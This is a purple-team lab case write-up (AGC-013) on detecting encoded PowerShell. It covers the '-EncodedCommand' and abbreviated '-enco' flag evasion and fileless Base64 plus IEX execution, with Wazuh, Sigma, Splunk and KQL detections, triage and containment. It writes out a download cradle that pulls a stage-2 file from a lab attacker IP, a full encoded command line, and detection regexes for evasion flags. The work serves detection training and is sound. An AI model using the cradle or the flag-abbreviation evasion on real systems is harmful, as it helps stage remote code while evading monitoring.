# AGC-013 — Encoded PowerShell Command (`-EncodedCommand`, `-enco` Evasion Hardening & Fileless `IEX`)

<p align="center">
  <img alt="Category" src="https://img.shields.io/badge/Category-02--Execution-0F766E?style=for-the-badge&labelColor=0B1220">
  <img alt="MITRE" src="https://img.shields.io/badge/MITRE-T1059.001%20%C2%B7%20T1027%20%C2%B7%20T1027.010%20%C2%B7%20T1105-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Verdict" src="https://img.shields.io/badge/Verdict-True%20Positive-critical?style=for-the-badge&labelColor=0B1220">
  <img alt="Confidence" src="https://img.shields.io/badge/Confidence-Critical-red?style=for-the-badge&labelColor=0B1220">
  <img alt="Methodology" src="https://img.shields.io/badge/Purple%20Team-Red%20%2B%20Blue%20Live-success?style=for-the-badge&labelColor=0B1220">
</p>

> **Role Attribution & Engineering Transparency:**  
> * **Live Red+Blue Execution, SIEM Triage & Incident Investigation:** Executed end-to-end by **Ali Hayder Fawzi (TOOSHY2)** acting as **SOC Tier-1 / Tier-2 Analyst**.  
> * **Tier-3 SIEM Infrastructure & Defensive Scripting Assistance:** The custom **Wazuh SOC Operations Dashboard** ([`docs/05-wazuh-soc-dashboard-and-rules.md`](../../../docs/05-wazuh-soc-dashboard-and-rules.md)), Tier-3 rules (`100113`, `100123`), and Blue Team automation helpers ([`Investigate-EncodedPS.ps1`](tools/Investigate-EncodedPS.ps1), [`Contain-AGC013.ps1`](tools/Contain-AGC013.ps1), and [`agc013-encoded-powershell.yml`](detections/agc013-encoded-powershell.yml)) were developed with **AI engineering assistance acting in a SOC Tier-3 / Detection Engineering role** under Ali's architectural direction, live testing, and review.

---

## 1. Executive Incident Brief & Case Metadata

| Case Attribute | Specification / Verified Value |
|:---|:---|
| **Incident ID** | `AGC-013` (`T100-013` — **Category `02-execution`, Case 3 of 8**) |
| **Primary Techniques** | `T1059.001` (PowerShell) · `T1027` (Obfuscated Files or Information) · `T1027.010` (Command Obfuscation) |
| **Supporting Techniques** | `T1105` (Ingress Tool Transfer — Stage-2 Pull from Kali) · `T1071.001` (Web Protocols: HTTP) |
| **Pyramid of Pain Level** | **Level 6 — TTPs (Tough!)** — Multi-variant PowerShell obfuscation + abbreviated flag evasion hardening + automated UTF-16LE decoding |
| **Investigating Analyst** | **Ali Hayder Fawzi (TOOSHY2)** |
| **Execution Window** | `2026-12-10` — `17:30` to `17:47 UTC` |
| **Target Endpoint** | `COMPROMISED-HOST-01` / `COMPROMISED-01` (`10.10.10.103` — `ASHFORDGROVE\michael.chen`, Wazuh Agent `004`) |
| **Adversary Host (Red)** | `EXT-ATTACKER-SIM` (`10.10.40.10:80` — hosting `/agc013-stage2.txt`) |
| **Perimeter Firewall** | `OPNsense-FW` (`10.10.10.1` — LAN `em1` rule `P14-RuleA`, `rulenr 121`) |
| **SIEM & Custom Rules** | `WAZUH-SIEM-01` (`10.10.30.10`) — Rules **`100113` (Lvl 12)** & **`100123` (Lvl 13 Evasion Hardening)** |
| **Triage Verdict** | **True Positive (Confirmed Multi-Vector Encoded PowerShell, `-enco` Bypass Hardening & Stage-2 Pull)** |
| **Triage Confidence** | **Critical** (`100%` precision — `0` FP on benign control, exact 5-tuple correlation across Sysmon EID 1/3, OPNsense `srcport 65400`, Wazuh, and Kali `http.log`) |
| **False Positive Twin** | [`AGC-081`](../../14-false-positive/AGC-081-encoded-powershell-backup/README.md) (*Encoded PowerShell: Legitimate Scheduled Backup*) |
| **MITRE Navigator Layer** | [`AGC-013.json`](../../../MITRE-Mapping/layers/AGC-013.json) |
| **Kill-Chain Context** | ◀ [`AGC-012`](../AGC-012-office-spawns-powershell/README.md) (Office Spawns PowerShell) · ▶ [`AGC-014`](../AGC-014-executable-from-temp/README.md) (Executable From Temp) |

### Executive Summary
Scenario **AGC-013** advances beyond single-command `-EncodedCommand` testing to validate a realistic **three-vector PowerShell obfuscation campaign** alongside a **live Red-vs-Blue detection evasion gap and remediation**:

1. **Benign Precision Control (`0 False Positives`):** Executed routine unencoded `powershell.exe -NoProfile -Command "Write-Output 'AGC-013-benign-control'"` — confirmed **zero alerts** from Rules `100113` and `100123`.
2. **Vector A — Classic UTF-16LE `-EncodedCommand` Stage-2 Pull (`T1059.001` + `T1027` + `T1105`):** Concealed an `Invoke-WebRequest` download cradle targeting `http://10.10.40.10/agc013-stage2.txt` inside a 396-character UTF-16LE Base64 payload (`PID 2852`, `17:32:22Z`). Triggered **Wazuh Rule `100113` (Level 12)** and correlated to the exact ephemeral TCP port **`65400`** across **Sysmon EID 3**, **OPNsense `P14-RuleA`** (`17:32:23`), and **Kali `/opt/attacker/logs/http.log`** (`17:32:24Z`, `WindowsPowerShell/5.1.26100.9818`).
3. **Vector B — Abbreviated Flag Bypass (`-enco`) & Tier-3 Hardening (`T1027.010`):** PowerShell accepts any unambiguous prefix abbreviation of `-EncodedCommand` (such as `-en`, `-enco`, `-encoded`, or `/enc`), bypassing naive SIEM regexes that only match `-(enc|encodedcommand|ec|e)`. Deployed **Tier-3 Hardening Rule `100123` (Level 13)**, which caught `-enco` (`PID 6536`, Document `dpkAYaIBVudfHul7JCFO`) with `100%` repeatability across two consecutive test runs.
4. **Vector C — Fileless .NET Decoding (`FromBase64String` + `IEX`):** Executed inline memory-only Base64 decoding (`PID 8472`) without using `-EncodedCommand` at all — caught cleanly via Sysmon EID 1 + built-in/custom PowerShell telemetry and automatically decoded by **`Investigate-EncodedPS.ps1`**.
5. **Automated Base64 Decoding, Live Posture Audit & Containment:** **`Investigate-EncodedPS.ps1`** automatically reversed all 6 captured UTF-16LE Base64 blobs into cleartext (exposing `http://10.10.40.10/agc013-stage2.txt`), confirmed **Script Block Logging (`EID 4104`, `106` recent events)** and **Module Logging (`EID 4103`)** are **ENABLED** on `COMPROMISED-01`, while exposing two live hardening gaps: **PowerShell Transcription (`DISABLED`)** and **Language Mode (`FullLanguage`)**. **`Contain-AGC013.ps1`** verified `0` active processes, `0` persistence entries across 4 vectors (including `$PROFILE`), and quarantined `C:\Windows\Temp\agc013.txt` with SHA-256 chain of custody.

---

## 2. Multi-Vector Validation Matrix & End-to-End Forensic Genealogy

### Four-Vector Test Matrix (Verified Across Two Consecutive Runs)

| Test Vector | Execution Technique | Run 2 PID (`UTC`) | Base64 Len | Decoded Cleartext Command | Detection Result |
|:---|:---|:---|:---:|:---|:---|
| **0. Control** | Unencoded PowerShell (`-Command`) | `17:32 UTC` | `0` | `Write-Output 'AGC-013-benign-control'` | **None (`0 FP`)** — Verified Precision |
| **A. Classic** | `-NoProfile -EncodedCommand <b64>` | `2852` (`17:32:22Z`) | `396` (UTF-16LE) | `(Invoke-WebRequest -Uri "http://10.10.40.10/agc013-stage2.txt" -UseBasicParsing).Content.Trim() \| Out-File C:\Windows\Temp\agc013.txt -Encoding utf8` | **Rule `100113` (Lvl 12)** + EID 3 (`:65400`) + OPNsense + Kali |
| **B. Evasion** | `-NoProfile -enco <b64>` (Abbreviated flag bypass) | `6536` (`17:32:23Z`) | `212` (UTF-16LE) | `Add-Content -Path C:\Windows\Temp\agc013.txt -Value "AGC-013-evasion-enco-test"` | **Rule `100123` (Lvl 13 — `T1027.010`)** |
| **C. Fileless** | `IEX (...[Convert]::FromBase64String('<b64>'))` | `8472` (`17:32:23Z`) | `212` (UTF-16LE) | `Add-Content -Path C:\Windows\Temp\agc013.txt -Value "AGC-013-fileless-iex-test"` | **Sysmon EID 1 + Wazuh `92057` (Lvl 12)** + Auto-Decoded |

### End-to-End Execution & 5-Tuple Network Correlation Graph

```mermaid
flowchart TB
    PS0["powershell.exe · PID 3212<br/>ASHFORDGROVE\michael.chen"]
    VA["Vector A · PID 2852 (17:32:22Z)<br/>-NoProfile -EncodedCommand (396 chars)<br/>Wazuh Rule 100113 (Lvl 12 · T1059.001, T1027)"]
    VB["Vector B · PID 6536 (17:32:23Z)<br/>-NoProfile -enco (212 chars · Bypass Test)<br/>Wazuh Rule 100123 (Lvl 13 · T1027.010)"]
    VC["Vector C · PID 8472 (17:32:23Z)<br/>IEX + [Convert]::FromBase64String (Fileless)<br/>Auto-Decoded by Investigate-EncodedPS.ps1"]
    FW["OPNsense-FW · 10.10.10.1 (17:32:23)<br/>em1 IN PASS · 10.10.10.103:65400 -> 10.10.40.10:80<br/>P14-RuleA (rulenr 121)"]
    KALI["EXT-ATTACKER-SIM · 10.10.40.10:80 (17:32:24Z)<br/>GET /agc013-stage2.txt<br/>UA: WindowsPowerShell/5.1.26100.9818"]
    OUT["C:\Windows\Temp\agc013.txt<br/>3 Verified Lines · Quarantined w/ SHA-256"]

    PS0 -->|"EID 1"| VA
    PS0 -->|"EID 1"| VB
    PS0 -->|"EID 1"| VC
    VA -->|"EID 3 · TCP :65400"| FW
    FW -->|"TCP/80"| KALI
    KALI -->|"Stage-2 Response"| OUT
    VB -->|"Append"| OUT
    VC -->|"Append"| OUT

    classDef parent fill:#0B1F2A,stroke:#2DD4BF,color:#CCFBF1
    classDef crit fill:#3B0D18,stroke:#F43F5E,color:#FFE4E6
    classDef net fill:#2A1D0B,stroke:#F59E0B,color:#FEF3C7
    class PS0 parent
    class VA,VB,VC crit
    class FW,KALI,OUT net
```

---

## 3. Hands-On Execution & Forensic Evidence (10 Live Captures)

### Step 1: Adversary Stage-2 Infrastructure Verification (`EXT-ATTACKER-SIM`)
Before endpoint execution, `EXT-ATTACKER-SIM` (`10.10.40.10`) was verified serving `AGC-013-stage2-beacon-verified` via `attacker-http.service` (`Main PID 510`, `/usr/bin/python3 /opt/attacker/http_sink.py 80`, `active (running)`):

![Kali Stage-2 Payload & HTTP Sink Active](screenshots/AGC-013-1.png)
*Figure 1: `EXT-ATTACKER-SIM` (`10.10.40.10`) confirming `/opt/attacker/www/index.html` contains `AGC-013-stage2-beacon-verified` and `attacker-http.service` is active on TCP port 80.*

---

### Step 2: Four-Vector PowerShell Execution & Kali Stage-2 Callback
On `COMPROMISED-HOST-01` (`5:32 PM` / `17:32 UTC`), all four paths ran sequentially: the benign unencoded precision control (`AGC-013-benign-control`), Vector A (`-EncodedCommand` fetching `http://10.10.40.10/agc013-stage2.txt`), Vector B (`-enco` abbreviated flag evasion), and Vector C (fileless `[Convert]::FromBase64String` + `IEX`). `Get-Content C:\Windows\Temp\agc013.txt` confirmed all three payload lines executed cleanly:

![Four-Vector PowerShell Execution on Victim Endpoint](screenshots/AGC-013-2.png)
*Figure 2: Elevated PowerShell on `COMPROMISED-HOST-01` (`17:32 UTC`) executing the benign control plus Vectors A, B, and C, confirming all three outputs inside `C:\Windows\Temp\agc013.txt`.*

On `EXT-ATTACKER-SIM` (`10.10.40.10`), `/opt/attacker/logs/http.log` logged the inbound Stage-2 callback from `10.10.10.103` at `2026-12-10T17:32:24Z` (and Run 1 at `17:30:52Z`) bearing the native `WindowsPowerShell/5.1.26100.9818` User-Agent:

![Kali HTTP Log Capturing PowerShell Stage-2 Pull](screenshots/AGC-013-3.png)
*Figure 3: `EXT-ATTACKER-SIM` (`tail -n 10 /opt/attacker/logs/http.log`) capturing `2026-12-10T17:32:24Z GET http src=10.10.10.103 path=/agc013-stage2.txt host=10.10.40.10` with `WindowsPowerShell/5.1.26100.9818` User-Agent.*

---

### Step 3: Live Wazuh SOC Tier-1 Operations Dashboard Alert Surge
Refreshing **Ashford Grove SOC — Tier-1 Execution & Alert Triage Operations** (`Last 15 minutes`, `17:31 UTC`) captured **`4` Custom Tier-3 Execution Alerts** (`2x Rule 100113` Level 12 + `2x Rule 100123` Level 13 across the two test runs) plus **`2x` built-in Rule `92057`** (Level 12 nested PowerShell), with **`0` false positives** on the benign unencoded control:

![Wazuh SOC Dashboard Live Surge](screenshots/AGC-013-4.png)
*Figure 4: Wazuh Tier-1 Operations Dashboard showing `7` Actionable / High-Critical Alerts, `4` Custom Tier-3 AGC Rules (`100113` Lvl 12 x2, `100123` Lvl 13 x2), MITRE breakdown (`T1059.001`, `T1027`, `T1027.010`), and single-endpoint isolation to `COMPROMISED-01`.*

---

### Step 4: Deep-Dive SIEM Triage — Tier-3 Evasion Hardening Rule `100123` (Level 13)
Inspecting Wazuh Discover document **`dpkAYaIBVudfHul7JCFO`** (`wazuh-alerts-4.x-2026.12.10`) verified that Rule **`100123` (Level 13)** caught the abbreviated `-enco` evasion flag that would bypass naive `-enc`/`-encodedcommand` rules:

| Wazuh / Sysmon Field | Verified Forensic Value |
|:---|:---|
| **Document ID / Index** | `dpkAYaIBVudfHul7JCFO` · `wazuh-alerts-4.x-2026.12.10` |
| **Agent / Source IP** | `004` (`COMPROMISED-01` — `10.10.10.103`) |
| **Rule ID / Level** | **`100123`** · **Level `13` (Critical)** · `firedtimes: 2` |
| **MITRE Mapping** | **`T1059.001`** (PowerShell) · **`T1027.010`** (Command Obfuscation) |
| **Process / Parent** | `powershell.exe` (`PID: 6536`, `OrigName: PowerShell.EXE`) ◀ `powershell.exe` (`PID: 3212`) |
| **Obfuscated CommandLine** | `"C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -enco QQBkAGQALQBDAG8AbgB0AGUAbgB0ACAALQBQAGEAdABoACAAQwA6AFwAVwBpAG4AZABvAHcAcwBcAFQAZQBtAHAAXABhAGcAYwAwADEAMwAuAHQAeAB0ACAALQBWAGEAbAB1AGUAIAAiAEEARwBDAC0AMAAxADMALQBlAHYAYQBzAGkAbwBuAC0AZQBuAGMAbwAtAHQAZQBzAHQAIgA=` |
| **User / Event UTC** | `ASHFORDGROVE\michael.chen` (Integrity: `Medium`) · `2026-12-10 17:32:23.163 UTC` (`RecordID: 51084`) |

![Wazuh Discover Sysmon Fields for Rule 100123](screenshots/AGC-013-5.png)
*Figure 5: Wazuh Discover (`dpkAYaIBVudfHul7JCFO`) highlighting Agent `COMPROMISED-01` (`10.10.10.103`), `-NoProfile -enco` Base64 command line, `OriginalFileName: PowerShell.EXE`, `ASHFORDGROVE\michael.chen`, and Sysmon Operational channel.*

![Wazuh Discover Rule 100123 Level 13 Metadata](screenshots/AGC-013-6.png)
*Figure 6: Lower section of Discover document `dpkAYaIBVudfHul7JCFO` highlighting `rule.id: 100123`, `rule.level: 13`, automatic MITRE tags `T1059.001` and `T1027.010`, and Tactics `Execution, Defense Evasion`.*

---

### Step 5: Exact 5-Tuple Perimeter Firewall Correlation (`OPNsense-FW`)
Drilling into **OPNsense ➔ Firewall: Log Files: Live View** (`http://10.10.10.1/ui/diagnostics/firewall/log`) proved exact 5-tuple network correlation down to the **ephemeral TCP source port `65400`** used by `powershell.exe` (`PID 2852`):

- **Timestamp:** `2026-12-10T17:32:23` | **Action:** `pass` (`dir: in`, `interface: em1`)
- **5-Tuple:** `TCP 10.10.10.103:65400 ➔ 10.10.40.10:80`
- **Firewall Rule:** `P14-RuleA: COMPROMISED-01 -> EXT-ATTACKER-SIM tcp/80 (phishing/C2 HTTP)` (`rulenr: 121`, `rid: 058eec2141611cad425560edfdfa2920`)

![OPNsense Live View Detailed Rule Info Modal](screenshots/AGC-013-7.png)
*Figure 7: OPNsense Live View Detailed Rule Info modal confirming `action: pass`, `src: 10.10.10.103`, `srcport: 65400`, `dst: 10.10.40.10:80`, and `label: P14-RuleA` at `2026-12-10T17:32:23`.*

---

### Step 6: Automated Base64 Decoding, EID 3 Correlation & Live Posture Audit
Executing **[`Investigate-EncodedPS.ps1`](tools/Investigate-EncodedPS.ps1)** (`17:46:22 UTC`) automatically extracted and decoded all 6 UTF-16LE Base64 blobs into cleartext (instantly surfacing the hidden Kali URL `http://10.10.40.10/agc013-stage2.txt`), correlated **Sysmon EID 3** (`PID 2852` `10.10.10.103:65400 -> 10.10.40.10:80` at `17:32:24Z`), and audited live PowerShell logging and Language Mode posture into `agc013-forensic-timeline.json`:

![Automated Base64 Decoding and EID 3 Egress Correlation](screenshots/AGC-013-8.png)
*Figure 8: `Investigate-EncodedPS.ps1` automatically decoding all UTF-16LE `-EncodedCommand`, `-enco`, and `FromBase64String` payloads into green cleartext, extracting `IOC URLs: http://10.10.40.10/agc013-stage2.txt`, and correlating Sysmon EID 3 (`PID 2852`, `srcport 65400`).*

---

### Step 7: Active Containment, 4-Point Persistence Sweep & SHA-256 Quarantine
Executing **[`Contain-AGC013.ps1`](tools/Contain-AGC013.ps1)** (`17:47:44 UTC`) confirmed `0` lingering encoded PowerShell processes, verified `0` persistence mechanisms across **Registry Run Keys, PowerShell `$PROFILE` scripts, Scheduled Tasks, and WMI Event Consumers**, and quarantined `C:\Windows\Temp\agc013.txt` with a verified SHA-256 digest:

![Active Containment, Persistence Sweep and SHA-256 Quarantine](screenshots/AGC-013-9.png)
*Figure 9: `Contain-AGC013.ps1` (`17:47:44 UTC`) showing `[OK]` across all 4 persistence checks, SHA-256 quarantine (`2BA8256599F5D61E9B5F075AB40DC8D2F21A85CD0696E735C8D2B0FBCEA7EA06`), `Original Temp path clean: True`, and production hardening commands.*

---

### Step 8: Tier-3 Detection Rules Verification (`local_rules.xml` Live in Wazuh)
Auditing **Wazuh ➔ Server Management ➔ Rules ➔ `local_rules.xml`** (`17:44 UTC`) confirmed both **`100113` (Level 12)** and the new evasion-hardening rule **`100123` (Level 13, `T1027.010`)** active in production:

![Wazuh Rules Manager Live Verification of Rules 100113 and 100123](screenshots/AGC-013-10.png)
*Figure 10: Wazuh Rules Manager displaying live custom rules `100113` (Encoded/Obfuscated PowerShell, Lvl 12) and `100123` (Abbreviated/Slash `EncodedCommand` flag evasion hardening, Lvl 13).*

---

## 4. Cross-Scenario False Positive Calibration (`AGC-013` vs. FP Twin `AGC-081`)

Seeing `-EncodedCommand` alone is **never sufficient to declare a breach** — legitimate IT platforms (SCCM/ConfigMgr, Azure DevOps, scheduled backup jobs) use Base64 encoding to preserve complex quoting across shells. Analysts must **always decode the blob and inspect execution context** before escalating:

| Triage Dimension | `AGC-013` — True Positive (This Case) | [`AGC-081`](../../14-false-positive/AGC-081-encoded-powershell-backup/README.md) — False Positive Twin |
|:---|:---|:---|
| **Decoded Payload** | `Invoke-WebRequest` pulling Stage-2 from external IP `10.10.40.10` + writing to `C:\Windows\Temp\` | Internal scheduled backup routine targeting sanctioned corporate storage |
| **Flag / Obfuscation Style** | Abbreviated evasion flag (`-enco`) + inline `IEX` + `FromBase64String` | Standard `-EncodedCommand` generated deterministically by backup orchestrator |
| **Network Egress (`EID 3`)** | Outbound `TCP/80` (`srcport 65400`) to untrusted `EXT-ATTACKER-SIM` (`10.10.40.10`) | None — or strictly internal SMB/HTTPS to authorized backup server |
| **Parent & User Context** | Interactive user shell (`ASHFORDGROVE\michael.chen`) on workstation `COMPROMISED-01` | Service account / Task Scheduler (`svchost.exe` / agent worker) during maintenance window |
| **Final SOC Verdict** | **True Positive — Escalate P1 (`Critical`)** | **False Positive — Close & Tune Whitelist by Parent + Decoded Hash** |

---

## 5. Live PowerShell Telemetry & Prevention Posture Audit (`COMPROMISED-01`)

Output exported directly by `Investigate-EncodedPS.ps1` (`agc013-forensic-timeline.json`, `2026-12-10T17:46:23Z`):

| Defensive Control | Live State on `COMPROMISED-01` | Operational Assessment & Action |
|:---|:---|:---|
| **Script Block Logging (`EID 4104`)** | **ENABLED** (`106` recent events) | **Strong Visibility:** Windows automatically logs de-obfuscated script blocks even when attackers nest multiple Base64/XOR layers. Ensure Wazuh ingests `Microsoft-Windows-PowerShell/Operational` EID `4104`. |
| **Module Logging (`EID 4103`)** | **ENABLED** | **Strong Visibility:** Captures pipeline execution details for `Invoke-WebRequest` and .NET calls. |
| **PowerShell Transcription** | **DISABLED (`GAP`)** | **Visibility Gap:** Enable central write-only transcript share via GPO for complete interactive session reconstruction. |
| **PowerShell Language Mode** | **`FullLanguage` (`GAP`)** | **Prevention Gap:** Allows unrestricted `[Convert]::FromBase64String`, `[Text.Encoding]::Unicode`, and raw .NET reflection. Enforce **`ConstrainedLanguage`** via WDAC/AppLocker in production. |

---

## 6. Multi-SIEM Portable Detection Engineering

### 6.1 Portable Sigma Rule (YAML)
Stored at [`detections/agc013-encoded-powershell.yml`](detections/agc013-encoded-powershell.yml) (detects standard `-EncodedCommand`, abbreviated/slash evasion flags `-en`/`-enco`/`/enc`, and inline .NET `FromBase64String`).

### 6.2 Splunk SPL (`index=sysmon EventCode=1`)
```spl
index=sysmon EventCode=1 (Image="*\\powershell.exe" OR Image="*\\pwsh.exe")
| rex field=CommandLine "(?i)(?:\s[-/](?:e|ec|en|enc|enco|encod|encode|encoded[a-z]*))\s+(?<b64_blob>[A-Za-z0-9+/=]{16,})"
| where isnotnull(b64_blob) OR like(CommandLine, "%FromBase64String%")
| table _time host User ParentImage ProcessId CommandLine b64_blob
| sort - _time
```

### 6.3 Microsoft Sentinel / Defender for Endpoint (KQL with Auto-Decode)
```kql
DeviceProcessEvents
| where Timestamp > ago(24h)
| where FileName in~ ("powershell.exe", "pwsh.exe")
| where ProcessCommandLine matches regex @"(?i)(\s[-/](e|ec|en|enc|enco|encod|encode|encoded[a-z]*)\s+[A-Za-z0-9+/=]{16,}|FromBase64String)"
| extend B64 = extract(@"(?i)\s[-/][a-z]+\s+([A-Za-z0-9+/=]{16,})", 1, ProcessCommandLine)
| extend DecodedUtf16 = replace_string(base64_decode_tostring(B64), "\x00", "")
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, ProcessCommandLine, DecodedUtf16
| order by Timestamp desc
```

---

## 7. NIST SP 800-61r2 Incident Response & Enterprise Hardening

```
            PHASE 1: DETECTION & ANALYSIS (T0 - 5m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
SIEM & Evasion Triage                            Auto-Decode & 5-Tuple Proof
- Confirm Rules 100113 (Lvl 12) &                - Run Investigate-EncodedPS.ps1.
  100123 (Lvl 13) on Wazuh Dashboard.            - Decode UTF-16LE Base64 blobs.
- Validate 0 FP on benign PowerShell.            - Match EID 3 :65400 -> OPNsense.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 2: CONTAINMENT & ERADICATION (T5m - 15m)
                               |
     +-------------------------+-------------------------+
     |                                                   |
Active Endpoint Containment                      Network & Scope Sweep
- Run Contain-AGC013.ps1:                        - Block 10.10.40.10:80 on OPNsense.
  * 0 active encoded PS processes.               - Hunt EID 4104 logs for hidden
  * 0 Run / $PROFILE / Task / WMI hits.            post-exploitation script blocks.
  * Quarantine agc013.txt w/ SHA-256.
     |                                                   |
     +-------------------------+-------------------------+
                               |
            PHASE 3: RECOVERY & PREVENTION HARDENING
                               |
     +-------------------------+-------------------------+
     |                                                   |
Close Live PowerShell Gaps                       Rule Hardening & Baseline
- Enforce Constrained Language Mode              - Retain Rule 100123 for flag
  via WDAC / AppLocker policy.                     abbreviation evasion (-enco).
- Enable central PS Transcription GPO.           - Baseline legitimate jobs (AGC-081).
```

> **Lab Continuity Note:** Containment quarantined `C:\Windows\Temp\agc013.txt` with full SHA-256 chain of custody while preserving `ASHFORDGROVE\michael.chen` and keeping `FullLanguage` unchanged so upcoming `02-execution` (`AGC-014` – `AGC-018`) scenarios remain unobstructed.

---

## 8. SOC L1 ➔ Tier 2 Escalation Ticket

```ini
[TICKET HANDOVER: TIER 1 -> TIER 2]
Ticket ID       : INC-AGC-013
Severity / Pri  : CRITICAL (P1 - Encoded PS + Evasion + C2)
Triage Verdict  : True Positive (Exec + Obfuscation + Pull)
Assigned Analyst: Ali (TOOSHY2) | Shift UTC: 2026-12-10
Affected Host   : COMPROMISED-01 (10.10.10.103) \ michael.chen
Adversary Infra : EXT-ATTACKER-SIM (10.10.40.10:80)

[INCIDENT SUMMARY]
Three obfuscated powershell.exe vectors ran under
ASHFORDGROVE\michael.chen: (A) UTF-16LE -EncodedCommand
(PID 2852) pulling /agc013-stage2.txt from 10.10.40.10:80,
(B) abbreviated flag -enco bypass (PID 6536), and (C)
fileless .NET FromBase64String + IEX (PID 8472).

[TRIAGE & FORENSIC EVIDENCE]
• Wazuh Alerts  : Rule 100113 (Lvl 12) & Rule 100123 (Lvl 13).
• Precision Test: Benign PowerShell control gave 0 FP hits.
• Auto-Decode   : Revealed http://10.10.40.10/agc013-stage2.txt
• Egress Proof  : EID 3 port 65400 -> OPNsense -> Kali http.log
• Posture Audit : EID 4104 ON (106); CLM & Transcript GAP.
• Containment   : 0 persistence; agc013.txt quarantined SHA256.

[ACTION ITEMS FOR TIER 2]
[ ] Block 10.10.40.10:80 at OPNsense perimeter firewall.
[ ] Hunt SIEM/proxy for WindowsPowerShell/5.1 outbound HTTP.
[ ] Review EID 4104 blocks on COMPROMISED-01 for follow-on.
[ ] Enable PowerShell Transcription & Constrained Language.
[ ] Validate encoded PS against AGC-081 backup baseline.
```

---

## 9. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Verified Evidence & Observation | Verdict / Confidence |
|:---|:---|:---|:---|:---|
| **Execution (`TA0002`)** | `T1059.001` | PowerShell | Three obfuscated `powershell.exe` executions (`PIDs 2852, 6536, 8472`) under `ASHFORDGROVE\michael.chen` — Wazuh Rules `100113` (Lvl 12) & `100123` (Lvl 13). | **True Positive / Critical** |
| **Defense Evasion (`TA0005`)** | `T1027` | Obfuscated Files or Information | UTF-16LE Base64 payloads (396 chars & 212 chars) plus fileless `[Convert]::FromBase64String` + `IEX` concealing download URLs and file paths. | **True Positive / Critical** |
| **Defense Evasion (`TA0005`)** | `T1027.010` | Command Obfuscation | Abbreviated PowerShell flag `-enco` (`PID 6536`, Doc `dpkAYaIBVudfHul7JCFO`) evading naive `-enc`/`-encodedcommand` rules — caught by hardened Rule `100123` (Lvl 13). | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1105` | Ingress Tool Transfer | `powershell.exe` (`PID 2852`) fetched `/agc013-stage2.txt` from `10.10.40.10:80` via `Invoke-WebRequest` (`Sysmon EID 3 :65400` + OPNsense `P14-RuleA` + Kali `http.log`). | **True Positive / Critical** |
| **Command & Control (`TA0011`)** | `T1071.001` | Application Layer: Web Protocols | Outbound HTTP GET logged at `17:32:24Z` on `EXT-ATTACKER-SIM` bearing `WindowsPowerShell/5.1.26100.9818` User-Agent. | **True Positive / High** |

---

## 10. Artifact & SHA-256 Chain of Custody

| Artifact / Binary | Path / Quarantine Location | SHA-256 Digest / Purpose |
|:---|:---|:---|
| `agc013.txt` (Quarantined) | `C:\SOC-Quarantine\AGC-013\agc013.txt.quarantined` | `2BA8256599F5D61E9B5F075AB40DC8D2F21A85CD0696E735C8D2B0FBCEA7EA06` |
| `powershell.exe` (Host Binary) | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `D8F182560210D43BAAF767D482AD1DC1207372522E91413B9D5E515A875E552D` |
| [`Investigate-EncodedPS.ps1`](tools/Investigate-EncodedPS.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-013\` & Repo `tools/` | Blue Team UTF-16LE Base64 auto-decoder, EID 3 correlator & EID 4104/CLM auditor |
| [`Contain-AGC013.ps1`](tools/Contain-AGC013.ps1) | `COMPROMISED-01:C:\SOC-Tools\AGC-013\` & Repo `tools/` | Blue Team 4-point persistence sweep (`$PROFILE` incl.) + SHA-256 quarantine utility |
| [`agc013-encoded-powershell.yml`](detections/agc013-encoded-powershell.yml) | Repo `detections/` | Portable Sigma detection rule + Splunk SPL & Sentinel KQL auto-decode queries |
